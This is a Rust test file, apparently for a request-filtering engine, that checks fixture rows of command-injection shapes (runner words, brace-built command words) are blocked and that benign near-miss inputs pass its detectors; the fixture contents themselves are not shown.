/// RCE-001 shapes 10 to 14 (B115): a command behind a word that runs the
/// command behind it, with its options, operands and command strings, and
/// behind the reserved words the gate keeps, in every scope.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_a_runner_word_rows_block() -> TestResult {
    check_fixture("command_behind_a_runner_word", COMMAND_BEHIND_A_RUNNER_WORD).await
}

/// The same rows with CRS off for the host: Lane 1 blocks each on its own.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_a_runner_word_rows_block_in_lane1() -> TestResult {
    check_fixture_in_lane1("command_behind_a_runner_word", COMMAND_BEHIND_A_RUNNER_WORD).await
}

/// RCE-001 shapes 9 and 10 (B115): a command word built by brace expansion or
/// with a braced named parameter inside it, in every scope.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn brace_built_command_word_rows_block() -> TestResult {
    check_fixture("brace_built_command_word", BRACE_BUILT_COMMAND_WORD).await
}

/// The same rows with CRS off for the host: Lane 1 blocks each on its own.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn brace_built_command_word_rows_block_in_lane1() -> TestResult {
    check_fixture_in_lane1("brace_built_command_word", BRACE_BUILT_COMMAND_WORD).await
}

/// The review's benign rows (quoted CSV, contractions, prose that names a
/// command, multi-line text, code next to markup) pass the engine with CRS
/// off for the host, as the benign corpus does...
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn benign_near_miss_rows_pass_the_engine() -> TestResult {
    check_fixture_on("benign_near_misses", BENIGN_NEAR_MISSES, &host_without_crs()).await
}

/// ...and every Lane 1 detector directly, as a body and as a query value.
#[test]
fn benign_near_miss_rows_pass_every_lane1_detector() -> TestResult {
    let rows = parse_rows(BENIGN_NEAR_MISSES)?;
    assert!(rows.iter().all(|r| !r.block), "benign fixture holds a block row");
    let failures = lane1_false_positives(rows.iter().map(|r| r.input.as_str()));
    report(&failures, "benign near-miss input(s) raised a Lane 1 detection");
    Ok(())
}

#[test]
fn fixture_literals_unescape() -> TestResult {
    assert_eq!(unescape(r#""a\nb\t\"c\" \'d\' \\""#)?, "a\nb\t\"c\" 'd' \\");
    assert_eq!(unescape(r#""1\u{b}\u{c}\u{4e2d}""#)?, "1\u{b}\u{c}\u{4e2d}");
    assert!(unescape(r#""\x41""#).is_err());
    assert!(unescape(r#""\u{110000}""#).is_err());
    assert!(unescape(r#""\u0041""#).is_err());
    assert!(unescape("no quotes").is_err());
    assert!(parse_rows("query\tblock\n").is_err());
    assert!(parse_rows("body\tblock\t\"x\"\n").is_err());
    Ok(())
}
